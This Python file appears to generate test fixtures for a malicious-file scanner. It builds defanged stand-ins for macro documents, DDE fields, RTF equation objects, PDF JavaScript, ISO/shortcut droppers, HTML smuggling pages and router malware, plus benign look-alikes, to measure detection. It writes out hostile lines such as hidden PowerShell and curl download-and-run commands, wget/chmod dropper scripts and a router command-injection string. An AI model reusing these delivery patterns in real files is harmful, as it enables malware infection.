"""Files in their real formats: harmless stand-ins that hide their content the way malicious documents do, and ordinary ones.

files.py writes the marks of a bad file into plain bytes. Here the marks are where real files have them: macro source is
packed as Office packs it, PDF objects are in object streams, disc images have folders, RTF objects are hexadecimal text.
Case N is always the same. Every script ends before the marked line, programs have no code, addresses are for documentation.
"""
import base64
import collections
import io
import random
import struct
import zipfile
import zlib

import files
from files import INJECT, elf, pe, prose, zipped

SCAN = None


# --- Writers ---------------------------------------------------------------------------------------------------------

def pack_macro(text):
    """[MS-OVBA] 2.4.1.3, with the longest match of the last bytes."""
    out = bytearray(b"\x01")
    for begin in range(0, len(text), 4096):
        chunk, body, at = text[begin : begin + 4096], bytearray(), 0
        while at < len(chunk):
            flag_at, flags = len(body), 0
            body.append(0)
            for bit in range(8):
                if at >= len(chunk):
                    break
                bits = max(4, (at - 1).bit_length()) if at else 4
                longest = min(len(chunk) - at, (0xFFFF >> bits) + 3)
                size, place = 0, -1
                for want in range(3, min(longest, 40) + 1):
                    found = chunk.rfind(chunk[at : at + want], 0, at)
                    if found == -1:
                        break
                    size, place = want, found
                if size:
                    body += struct.pack("<H", (at - place - 1) << (16 - bits) | (size - 3))
                    flags |= 1 << bit
                    at += size
                else:
                    body.append(chunk[at])
                    at += 1
            body[flag_at] = flags
        out += struct.pack("<H", 0xB000 | (len(body) - 1)) + body
    return bytes(out)


def ole(streams, class_id=bytes(16)):
    """A compound file. streams: [("Folder/Name", bytes)]"""
    entries, folders = [["Root Entry", 5, None, b"", class_id]], {"": 0}
    for path, data in streams:
        parts = path.split("/")
        for depth in range(1, len(parts)):
            folder = "/".join(parts[:depth])
            if folder not in folders:
                folders[folder] = len(entries)
                entries.append([parts[depth - 1], 1, folders["/".join(parts[: depth - 1])], b"", bytes(16)])
        entries.append([parts[-1], 2, folders["/".join(parts[:-1])], data, bytes(16)])
    sectors, fat, mini, mini_fat, starts = [], [], b"", [], []

    def store(data):
        if not data:
            return 0xFFFFFFFE
        first, count = len(sectors), (len(data) + 511) // 512
        sectors.extend(data[i * 512 : i * 512 + 512].ljust(512, b"\0") for i in range(count))
        fat.extend([*range(first + 1, first + count), 0xFFFFFFFE])
        return first

    for entry in entries:
        data = entry[3]
        if 0 < len(data) < 4096:
            first, count = len(mini_fat), (len(data) + 63) // 64
            mini_fat += [*range(first + 1, first + count), 0xFFFFFFFE]
            mini += data.ljust(count * 64, b"\0")
            starts.append(first)
        else:
            starts.append(store(data))
    starts[0] = store(mini)
    first_mini = store(struct.pack(f"<{len(mini_fat)}I", *mini_fat).ljust((len(mini_fat) + 127) // 128 * 512, b"\xff"))
    last_child, rows = {}, []
    for number, (name, kind, parent, data, clsid) in enumerate(entries):
        rows.append([name, kind, 0xFFFFFFFF, 0xFFFFFFFF, clsid, starts[number], len(mini) if number == 0 else len(data)])
        if parent is not None:
            if parent in last_child:
                rows[last_child[parent]][2] = number
            else:
                rows[parent][3] = number
            last_child[parent] = number
    raw = b"".join((n.encode("utf-16-le").ljust(64, b"\0") + struct.pack("<HBBIII16sIQQIQ", 2 * len(n) + 2, k, 1, 0xFFFFFFFF, right, child, c, 0, 0, 0, s, z))
                   for n, k, right, child, c, s, z in rows)
    first_dir = store(raw.ljust((len(raw) + 511) // 512 * 512, b"\0"))
    need = 1
    while need * 128 < len(sectors) + need:
        need += 1
    place = len(sectors)
    fat += [0xFFFFFFFD] * need
    table = struct.pack(f"<{len(fat)}I", *fat).ljust(need * 512, b"\xff")
    sectors.extend(table[i * 512 : i * 512 + 512] for i in range(need))
    head = (b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + bytes(16) + struct.pack("<HHHHH6xIIIIIIIII", 0x3E, 3, 0xFFFE, 9, 6, 0, need, first_dir, 0, 4096,
            first_mini, (len(mini_fat) + 127) // 128, 0xFFFFFFFE, 0))
    return head + struct.pack("<109I", *(list(range(place, place + need)) + [0xFFFFFFFF] * (109 - need))) + b"".join(sectors)


def macros(r, *modules, where="VBA"):
    """The streams of a macro project. In front of the source is compiled code, here random bytes."""
    return [(f"{where}/dir", pack_macro(b"\x01\0\x04\0\0\0" + r.randbytes(90))), (f"{where}/_VBA_PROJECT", b"\xcc\x61" + r.randbytes(60)),
            *((f"{where}/Module{i}", r.randbytes(r.randrange(300, 1500)) + pack_macro(b'Attribute VB_Name = "Module%d"\r\n' % i + text)) for i, text in enumerate(modules))]


def book(r, state, formula):
    """The records of an old workbook with an Excel 4 macro sheet."""
    def record(kind, body):
        return struct.pack("<HH", kind, len(body)) + body
    name = r.choice(files.WORDS).encode()
    return (record(0x809, bytes(16)) + record(0x85, struct.pack("<IBBBB", 999, state, 1, len(name), 0) + name)
            + record(0x06, struct.pack("<HHH8sHIH", 1, 1, 15, bytes(8), 0, 0, len(formula)) + formula) + record(0x0A, b"")).ljust(4200, b"\0")


def packed_pdf(r, objects, script=b""):
    """The objects are in a compressed object stream, as every newer program writes them."""
    inside = zlib.compress(b"\n".join(objects))
    page = zlib.compress(b"BT /F1 12 Tf 72 720 Td (" + prose(r, 60) + b") Tj ET")
    out = b"%%PDF-1.7\n5 0 obj<</Length %d/Filter/FlateDecode>>stream\n%s\nendstream endobj\n" % (len(page), page)
    if script:
        packed = zlib.compress(script)
        out += b"7 0 obj<</Length %d/Filter[/FlateDecode]>>stream\r\n%s\nendstream endobj\n" % (len(packed), packed)
    return out + b"9 0 obj<</Type/ObjStm/N %d/First 9/Length %d/Filter/FlateDecode>>stream\n%s\nendstream endobj\n%%%%EOF" % (len(objects), len(inside), inside)


def disc(members):
    """An ISO 9660 image with long names (Joliet)."""
    names, data, start = b"", b"", 21
    for name, body in members:
        raw = name.encode("utf-16-be")
        row = struct.pack("<BBI4xI4x7xBBBHxxB", 34 + len(raw) - len(raw) % 2, 0, start, len(body), 0, 0, 0, 1, len(raw)) + raw
        names += row.ljust(34 + len(raw) - len(raw) % 2, b"\0")
        body = body.ljust((len(body) + 2047) // 2048 * 2048, b"\0")
        data, start = data + body, start + len(body) // 2048
    root = struct.pack("<BBI4xI4x", 34, 0, 20, 2048).ljust(34, b"\0")

    def volume(kind, wide=b""):
        block = bytearray(2048)
        block[:6], block[88 : 88 + len(wide)], block[156 : 156 + 34] = bytes((kind,)) + b"CD001", wide, root
        return bytes(block)
    return bytes(16 * 2048) + volume(1) + volume(2, b"%/E") + volume(255) + bytes(2048) + names.ljust(2048, b"\0") + data


def package(name, body):
    """What a document stores for a file to be opened by a double click."""
    inner = struct.pack("<H", 2) + name.encode() + b"\0C:\\" + name.encode() + b"\0" + struct.pack("<II", 0x30000, 4) + b"C:\\\0" + struct.pack("<I", len(body)) + body
    return struct.pack("<I", len(inner)) + inner


def rtf(r, kind, inner, update=False, junk=False):
    name = kind.encode() + b"\0"
    raw = struct.pack("<III", 0x501, 2, len(name)) + name + bytes(8) + struct.pack("<I", len(inner)) + inner
    digits = raw.hex().encode()
    if junk:  # groups, control words and spaces between the digits, which Word leaves out
        digits = b"".join(digits[i : i + 7] + r.choice((b"\r\n", b" ", b"{\\*\\x%d }" % i, b"\\b0 ")) for i in range(0, len(digits), 7))
    return (b"{\\rtf1\\ansi " + prose(r, 40) + b"\\par{\\object\\objemb" + (b"\\objupdate" if update else b"") + b"{\\*\\objclass " + kind.encode()
            + b"}{\\*\\objdata " + digits + b"}}}")


def shortcut(target, arguments, flags=0xA0):
    text = "".join(struct.pack("<H", len(s)).decode("latin-1") + s.encode("utf-16-le").decode("latin-1") for s in (target, arguments)).encode("latin-1")
    return b"\x4c\0\0\0\x01\x14\x02\0\0\0\0\0\xc0\0\0\0\0\0\0\x46" + struct.pack("<I", flags | 8) + bytes(52) + text


def locked(members):
    """A zip archive that says its files need a password. Their content is random."""
    raw = bytearray(zipped(random.Random(1), members, True))
    at = 0
    while (at := raw.find(b"PK\x03\x04", at)) != -1:
        raw[at + 6] |= 1
        at += 4
    at = 0
    while (at := raw.find(b"PK\x01\x02", at)) != -1:
        raw[at + 8] |= 1
        at += 4
    return bytes(raw)


def ooxml(r, extra=(), kind="word", body=b"", rels=b""):
    name = "word/document.xml" if kind == "word" else "xl/workbook.xml"
    links = b'<Relationships xmlns="x"><Relationship Id="r1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/styles" Target="styles.xml"/>' + rels + b"</Relationships>"
    return zipped(r, [("[Content_Types].xml", b"<Types/>"), (name, b"<w:document>" + prose(r, 60) + body + b"</w:document>"),
                      (f"{kind}/_rels/document.xml.rels", links), *extra])


def relation(kind, target):
    return (b'<Relationship Id="r9" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/%s" Target="%s" TargetMode="External"/>'
            % (kind.encode(), target.encode()))


def host(r):
    return f"{r.choice(('192.0.2', '198.51.100', '203.0.113'))}.{r.randrange(1, 255)}"


# --- Texts -----------------------------------------------------------------------------------------------------------

def launch_macro(r):
    start = r.choice((b"Sub AutoOpen()", b"Private Sub Document_Open()", b"Sub Workbook_Open()", b"Sub Auto_Open()"))
    task = r.choice((
        b'CreateObject("WScript.Shell").Run "powershell -w hidden -enc %s", 0' % base64.b64encode(r.randbytes(45)),
        b'Shell "cmd.exe /c curl http://%s/%d -o %%TEMP%%\\a.exe", vbHide' % (host(r).encode(), r.randrange(9999)),
        b'Set x = CreateObject("MSXML2.XMLHTTP"): x.Open "GET", "http://%s/a", False: x.Send\r\n  Shell Environ("TEMP") & "\\a.exe"' % host(r).encode()))
    return start + b"\r\n  Exit Sub\r\n  " + task + b"\r\nEnd Sub\r\n' " + prose(r, 40)


def hidden_macro(r):
    name = b"".join(b"Chr(%d) & " % c for c in b"WScript.Shell")[:-3]
    return (b"Private Sub Document_Open()\r\n  Exit Sub\r\n  a = " + name + b"\r\n  Set s = CreateObject(a)\r\n  s.Run StrReverse(\"%s\"), 0\r\nEnd Sub\r\n' "
            % b"powershell -enc "[::-1] + prose(r, 40))


def office_macro(r):
    return r.choice((
        b"Sub FormatTable()\r\n  Dim c As Range\r\n  For Each c In Selection\r\n    c.Interior.Color = vbYellow\r\n  Next c\r\nEnd Sub\r\n",
        b"Private Sub Workbook_Open()\r\n  Application.StatusBar = \"Ready\"\r\n  Worksheets(1).Activate\r\nEnd Sub\r\n",
        b"Sub PrintAll()\r\n  Dim s As Shape\r\n  For Each s In ActiveSheet.Shapes: s.Visible = False: Next\r\n  ActiveSheet.PrintOut\r\nEnd Sub\r\n",
        b"Sub OpenFolder()\r\n  Shell \"explorer.exe \" & ThisWorkbook.Path, vbNormalFocus\r\nEnd Sub\r\n")) + b"' " + prose(r, 40)


def smuggling_page(r, name, data):
    return (b"<html><body>" + prose(r, 30) + b"<script>throw 0;var d=atob('" + base64.b64encode(data) + b"');var b=new Blob([d]);var a=document.createElement('a');"
            b"a.href=URL.createObjectURL(b);a.download='" + name.encode() + b"';a.click()</script></body></html>")


def router_script(r, places=("mips", "mpsl", "arm7", "x86")):
    h = host(r).encode()
    return b"#!/bin/sh\nexit 0\ncd /tmp || cd /var/run\n" + b"".join(b"wget http://%s/%s; chmod 777 %s; ./%s; rm -f %s\n" % (h, p.encode(), p.encode(), p.encode(), p.encode()) for p in places)


EQUATION = bytes.fromhex("02ce020000000000c000000000000046")
ATTACK = b"function f(){return;}\nvar u=unescape('%u9090%u9090');Collab.getIcon(u);"

BAD = {
    "macro": {
        "newer document": lambda r, n: (f"o{n}.docm", ooxml(r, [("word/vbaProject.bin", ole(macros(r, launch_macro(r))))])),
        "older document": lambda r, n: (f"o{n}.doc", ole([("WordDocument", r.randbytes(5000)), *macros(r, launch_macro(r), where="Macros/VBA")])),
        "older table": lambda r, n: (f"o{n}.xls", ole([("Workbook", r.randbytes(5000)), *macros(r, launch_macro(r), where="_VBA_PROJECT_CUR/VBA")])),
        "names put together": lambda r, n: (f"o{n}.docm", ooxml(r, [("word/vbaProject.bin", ole(macros(r, hidden_macro(r))))])),
        "among harmless ones": lambda r, n: (f"o{n}.xlsm", ooxml(r, [("xl/vbaProject.bin", ole(macros(r, office_macro(r) * 20, launch_macro(r), office_macro(r))))], "xl")),
        "in a zip": lambda r, n: (f"o{n}.zip", zipped(r, [(f"o{n}.docm", ooxml(r, [("word/vbaProject.bin", ole(macros(r, launch_macro(r))))]))])),
    },
    "macro sheet": {
        "hidden, older table": lambda r, n: (f"t{n}.xls", ole([("Workbook", book(r, r.choice((1, 2)), b"\x17\x05\0" + b"a.exe" + b"\x42\x01\x6e\0"))])),
        "newer table": lambda r, n: (f"t{n}.xlsm", ooxml(r, [("xl/macrosheets/sheet1.xml", b'<xm:macrosheet><c r="A1"><f>HALT()</f></c><c r="A2"><f>EXEC("cmd /c ' + prose(r, 1) + b'")</f></c></xm:macrosheet>')], "xl")),
    },
    "document that calls out": {
        "field": lambda r, n: (f"d{n}.docx", ooxml(r, body=b'<w:r><w:instrText>DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/c rem %d"</w:instrText></w:r>' % n)),
        "field in pieces": lambda r, n: (f"d{n}.docx", ooxml(r, body=b"<w:r><w:instrText>DDE</w:instrText></w:r><w:r><w:instrText>AUTO</w:instrText></w:r><w:r><w:instrText> cmd.exe \"/c rem %d\"</w:instrText></w:r>" % n)),
        "page as object": lambda r, n: (f"d{n}.docx", ooxml(r, rels=relation("oleObject", f"mhtml:http://{host(r)}/a.html!x-usc:http://{host(r)}/a.html"))),
        "template from an address": lambda r, n: (f"d{n}.docx", ooxml(r, rels=relation("attachedTemplate", f"http://{host(r)}/t{n}.dotm"))),
    },
    "RTF object": {
        "equation": lambda r, n: (f"r{n}.doc", rtf(r, "Equation.3", ole([("Equation Native", r.randbytes(200))], EQUATION), True)),
        "equation under another name": lambda r, n: (f"r{n}.rtf", rtf(r, "Word.Document.8", ole([("Equation Native", r.randbytes(200))], EQUATION), True)),
        "digits disturbed": lambda r, n: (f"r{n}.rtf", rtf(r, "Equation.3", ole([("Equation Native", r.randbytes(200))], EQUATION), True, True)),
        "carries a program": lambda r, n: (f"r{n}.rtf", rtf(r, "Package", package("a.exe", pe(r, INJECT[:4], dense=True)))),
    },
    "document with a program": {
        "older document": lambda r, n: (f"p{n}.doc", ole([("WordDocument", r.randbytes(5000)), ("ObjectPool/_1/\x01Ole10Native", package("a.exe", pe(r, dense=True)))])),
        "newer document": lambda r, n: (f"p{n}.docx", ooxml(r, [("word/embeddings/oleObject1.bin", ole([("\x01Ole10Native", package("a.exe", pe(r, INJECT[:4], dense=True)))]))])),
    },
    "PDF": {
        "attack in packed objects": lambda r, n: (f"f{n}.pdf", packed_pdf(r, [b"<</Type/Catalog/OpenAction 3 0 R>>", b"<</S/JavaScript/JS 7 0 R>>"], ATTACK)),
        "starts a program": lambda r, n: (f"f{n}.pdf", packed_pdf(r, [b"<</Type/Catalog/OpenAction<</S/Launch/F(a.exe)>>>>"])),
        "script starts by itself": lambda r, n: (f"f{n}.pdf", packed_pdf(r, [b"<</Type/Catalog/OpenAction 3 0 R>>", b"<</S/JavaScript/JS (app.launchURL\\('http://%s/'\\))>>" % host(r).encode()])),
    },
    "disc image": {
        "shortcut beside a library": lambda r, n: (f"i{n}.iso", disc([(f"invoice{n}.lnk", shortcut("..\\rundll32.exe", "a.dll,Start")), ("a.dll", pe(r))])),
        "injecting program": lambda r, n: (f"i{n}.iso", disc([("readme.txt", prose(r, 9)), (f"invoice{n}.exe", pe(r, INJECT[:4], dense=True))])),
        "in a zip": lambda r, n: (f"i{n}.zip", zipped(r, [(f"i{n}.iso", disc([(f"invoice{n}.lnk", shortcut("cmd.exe", "/c exit & start a.exe")), ("a.exe", pe(r, dense=True))]))])),
    },
    "shortcut": {
        "fetches": lambda r, n: (f"s{n}.lnk", shortcut("..\\..\\Windows\\System32\\cmd.exe", f"/c exit & powershell -w hidden iwr http://{host(r)}/a -o a.exe")),
        "page from an address": lambda r, n: (f"s{n}.lnk", shortcut("..\\System32\\mshta.exe", f"http://{host(r)}/a{n}.hta")),
    },
    "web page that brings a file": {
        "program in a zip": lambda r, n: (f"w{n}.html", smuggling_page(r, f"invoice{n}.zip", zipped(r, [(f"invoice{n}.exe", pe(r, INJECT[:4], dense=True))])), "text/html"),
        "plain program": lambda r, n: (f"w{n}.html", smuggling_page(r, f"invoice{n}.exe", pe(r, dense=True)), "text/html"),
        "disc image with a shortcut": lambda r, n: (f"w{n}.html", smuggling_page(r, f"i{n}.zip", zipped(r, [(f"i{n}.iso", disc([(f"i{n}.lnk", shortcut("cmd.exe", "/c exit & a.exe")), ("a.exe", pe(r, dense=True))]))])), "text/html"),
        "zip under a password": lambda r, n: (f"w{n}.html", smuggling_page(r, f"i{n}.zip", locked([(f"i{n}.exe", r.randbytes(900))])), "text/html"),
    },
    "script that brings a program": {
        "text of a program": lambda r, n: (f"b{n}.ps1", b"exit\n$b=[Convert]::FromBase64String('" + base64.b64encode(pe(r, INJECT[:4], dense=True)) + b"');[Reflection.Assembly]::Load($b)"),
        "router, four processors": lambda r, n: (f"b{n}.sh", router_script(r)),
        "router, hidden name": lambda r, n: ("", b"exit\ncd /tmp;curl -O http://%s/a%d;chmod +x a%d;mv a%d /tmp/.x;/tmp/.x" % (host(r).encode(), n, n, n)),
    },
    "router malware": {
        "breaks into others": lambda r, n: (f"m{n}", elf(r, (b"POST /ctrlt/DeviceUpgrade_1 HTTP/1.1", b"$(/bin/busybox wget -g %s -l /tmp/a; chmod 777 /tmp/a)" % host(r).encode(), b"%d" % n))),
        "names hidden with a key": lambda r, n: (f"m{n}", elf(r, [bytes(b ^ (1 + n % 255) for b in name) for name in (b"/dev/watchdog", b"/dev/misc/watchdog", b"/proc/net/tcp")])),
    },
    "locked archive": {"two endings": lambda r, n: (f"l{n}.zip", locked([(f"invoice{n}.pdf.exe", r.randbytes(900))]))},
}

GOOD = {
    "tool for routers": lambda r, n: (f"busybox{n}", elf(r, (b"/dev/watchdog", b"/proc/net/tcp", b"wget", b"chmod", b"/bin/busybox", b"tftp -g -r FILE HOST"))),
    "table with macros": lambda r, n: (f"a{n}.xlsm", ooxml(r, [("xl/vbaProject.bin", ole(macros(r, office_macro(r), office_macro(r))))], "xl")),
    "older table with macros": lambda r, n: (f"a{n}.xls", ole([("Workbook", r.randbytes(5000)), *macros(r, office_macro(r), where="_VBA_PROJECT_CUR/VBA")])),
    "older document": lambda r, n: (f"a{n}.doc", ole([("WordDocument", r.randbytes(5000)), ("1Table", r.randbytes(4500)), ("\x05SummaryInformation", prose(r, 20))])),
    "document with a table in it": lambda r, n: (f"a{n}.docx", ooxml(r, [("word/embeddings/oleObject1.bin", ole([("Workbook", r.randbytes(5000))]))])),
    "document with links": lambda r, n: (f"a{n}.docx", ooxml(r, rels=relation("hyperlink", f"http://{host(r)}/x") + relation("hyperlink", "https://example.com/a") + relation("image", "https://example.com/a.png"))),
    "document with fields": lambda r, n: (f"a{n}.docx", ooxml(r, body=b"<w:r><w:instrText> TOC \\o \"1-3\" </w:instrText></w:r><w:r><w:instrText>PAGE</w:instrText></w:r>")),
    "company template": lambda r, n: (f"a{n}.docx", ooxml(r, rels=relation("attachedTemplate", "file:///C:\\Templates\\letter.dotx"))),
    "RTF letter with a picture": lambda r, n: (f"a{n}.rtf", b"{\\rtf1 " + prose(r, 40) + b"{\\pict\\pngblip " + r.randbytes(900).hex().encode() + b"}}"),
    "RTF with a formula": lambda r, n: (f"a{n}.rtf", rtf(r, "Equation.3", ole([("Equation Native", r.randbytes(200))], EQUATION))),
    "newer PDF": lambda r, n: (f"a{n}.pdf", packed_pdf(r, [b"<</Type/Catalog/OpenAction[3 0 R/Fit]/Pages 2 0 R>>", b"<</Type/Pages/Kids[3 0 R]>>"]), "application/pdf"),
    "newer PDF form": lambda r, n: (f"a{n}.pdf", packed_pdf(r, [b"<</Type/Catalog/AcroForm 4 0 R>>", b"<</FT/Tx/AA<</F 6 0 R>>>>", b"<</S/JavaScript/JS 7 0 R>>"], b"function sum(){event.value=1;} AFNumber_Format(2);"), "application/pdf"),
    "software on a disc": lambda r, n: (f"a{n}.iso", disc([("setup.exe", pe(r, ("CreateFileW",))), ("autorun.inf", b"[autorun]\r\nopen=setup.exe"), ("readme.txt", prose(r, 30))])),
    "shortcut to a program": lambda r, n: (f"a{n}.lnk", shortcut("..\\Program Files\\Editor\\editor.exe", "--new-window")),
    "web page with pictures": lambda r, n: (f"a{n}.html", b"<html><img src='data:image/png;base64," + base64.b64encode(b"\x89PNG\r\n\x1a\n" + r.randbytes(900)) + b"'>" + prose(r, 30), "text/html"),
    "page that saves a table": lambda r, n: (f"a{n}.html", smuggling_page(r, "table.xlsx", ooxml(r, kind="xl")), "text/html"),
    "install script": lambda r, n: (f"a{n}.sh", b"#!/bin/sh\nset -e\ncurl -fsSL https://example.com/tool-%d -o /usr/local/bin/tool\nchmod +x /usr/local/bin/tool\n/usr/local/bin/tool --version\n" % n),
    "locked archive": lambda r, n: (f"a{n}.zip", locked([(f"salary{n}.pdf", r.randbytes(900))])),
    "document with a letter in it": lambda r, n: (f"a{n}.doc", ole([("WordDocument", r.randbytes(5000)), ("ObjectPool/_1/\x01Ole10Native", package("letter.txt", prose(r, 90)))])),
}


def make(n):
    """-> (is it a stand-in for a bad file, family, trick, name, bytes, declared type)"""
    r = random.Random(f"format:{n}")
    if r.random() < .6:
        family = r.choice(sorted(BAD))
        trick = r.choice(sorted(BAD[family]))
        name, data, *mime = BAD[family][trick](r, n)
        return True, family, trick, name, data, (mime or [""])[0]
    family = r.choice(sorted(GOOD))
    name, data, *mime = GOOD[family](r, n)
    return False, family, "", name, data, (mime or [""])[0]


def job(span):
    global SCAN
    if SCAN is None:
        SCAN = files.scanner.PipelineScanner(yara_rules_path=files.RULES)
    count = collections.Counter()
    for n in range(*span):
        is_bad, family, trick, name, data, mime = make(n)
        verdict = SCAN.scan_bytes(data, name, mime)
        count["bad" if is_bad else "good", family, trick, "blocked" if verdict.malicious else "suspicious" if verdict.score >= 40 else "clean"] += 1
    return count
